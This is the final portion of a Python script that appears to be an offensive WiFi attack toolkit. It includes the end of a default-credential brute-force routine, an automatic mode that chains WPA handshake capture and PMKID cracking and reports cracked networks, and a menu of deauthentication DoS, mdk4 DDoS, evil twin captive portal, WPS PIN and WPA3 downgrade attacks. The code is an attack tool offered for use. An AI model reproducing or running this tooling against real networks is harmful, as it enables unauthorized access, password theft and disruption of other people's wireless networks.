                            log(f"[FOUND] {gateway} - {user}:{pw}", G)
                            break
                    except:
                        pass
    except:
        pass


# ============================================================
# MODULE 10: FULL AUTO ATTACK (ALL MODULES)
# ============================================================
def module_full_auto():
    print_section("FULL AUTO ATTACK - ALL MODULES")
    
    log("Running all attacks sequentially. This will take a while!", Y)
    
    # Module sequence
    module_handshake_capture()
    time.sleep(2)
    module_pmkid_attack()
    time.sleep(2)
    
    # WPS attack
    log("Skipping WPS Pixie-Dust in auto mode (time-intensive)", Y)
    
    log("\n" + "="*60, G)
    log("FULL AUTO ATTACK COMPLETE!", G)
    log("="*60, G)
    
    # Summary
    if os.path.exists(f"{WORKING_DIR}/cracked.txt"):
        with open(f"{WORKING_DIR}/cracked.txt") as f:
            data = f.read()
        if data.strip():
            log(f"Cracked Networks:\n{data}", G)
    
    log(f"Output saved to: {WORKING_DIR}/", B)


# ============================================================
# HELP / PRINT SECTION
# ============================================================
def print_section(title):
    print(f"\n{Y}{'='*60}{W}")
    print(f"{Y}{title}{W}")
    print(f"{Y}{'='*60}{W}")


# ============================================================
# MAIN MENU
# ============================================================
def main_menu():
    os.system('clear')
    print(f"{M}{BANNER}{W}")
    print(f" {B}Target: {W}{TARGET_ESSID or 'Not selected'}")
    print(f" {B}Interface: {W}{INTERFACE or 'Not set'}")
    print(f" {B}Monitor: {W}{MON_INTERFACE or 'Not set'}")
    print(f" {B}Wordlist: {W}{WORDLIST}")
    print(f" {B}Output: {W}{WORKING_DIR}/")
    
    print(f"\n{Y}{'='*60}{W}")
    print(f" {BOLD}ATTACK MODULES:{W}")
    print(f"{Y}{'='*60}{W}")
    print(f"  {C}[1]{W}  Handshake Capture + Dictionary Attack")
    print(f"  {C}[2]{W}  PMKID Attack (Clientless WPA2)")
    print(f"  {C}[3]{W}  WPS Pixie-Dust / PIN Attack")
    print(f"  {C}[4]{W}  Deauthentication Attack (DoS)")
    print(f"  {C}[5]{W}  mdk4 DDoS / Amok Attack")
    print(f"  {C}[6]{W}  Evil Twin + Captive Portal")
    print(f"  {C}[7]{W}  WPA3 Dragonblood / Downgrade")
    print(f"  {C}[8]{W}  Bettercap Auto WiFi PWN")
    print(f"  {C}[9]{W}  Default Credential Exploit")
    print(f"  {C}[10]{W} FULL AUTO - All Attacks")
    print(f"  {C}[S]{W}  Scan Networks")
    print(f"  {C}[I]{W}  Change Interface")
    print(f"  {C}[0]{W}  Exit")
    print(f"{Y}{'='*60}{W}")


def main():
    global INTERFACE, MON_INTERFACE, WORDLIST
    
    check_root()
    check_deps()
    select_interface()
    enable_monitor()
    os.makedirs(WORKING_DIR, exist_ok=True)
    
    while True:
        main_menu()
        choice = input(f"\n{B}Select option: {W}").strip().lower()
        
        if choice == "1":
            module_handshake_capture()
        elif choice == "2":
            module_pmkid_attack()
        elif choice == "3":
            module_wps_pin_attack()
        elif choice == "4":
            module_deauth_attack()
        elif choice == "5":
            module_ddos_attack()
        elif choice == "6":
            module_evil_twin()
        elif choice == "7":
            module_wpa3_attack()
        elif choice == "8":
            module_bettercap()
        elif choice == "9":
            module_default_creds()
        elif choice == "10":
            module_full_auto()
        elif choice == "s":
            nets = scan_networks(15)
            for n in nets:
                print(f"  {n['bssid']} | ch {n['channel']} | {n['essid']}")
            input(f"\n{B}Press Enter...{W}")
        elif choice == "i":
            disable_monitor()
            select_interface()
            enable_monitor()
        elif choice == "0":
            break
        
        if choice not in ['i', 's'] and choice:
            input(f"\n{Y}Press Enter to continue...{W}")
    
    cleanup()
    log("Exiting. Allah Hafiz!", G)


if __name__ == "__main__":
    main()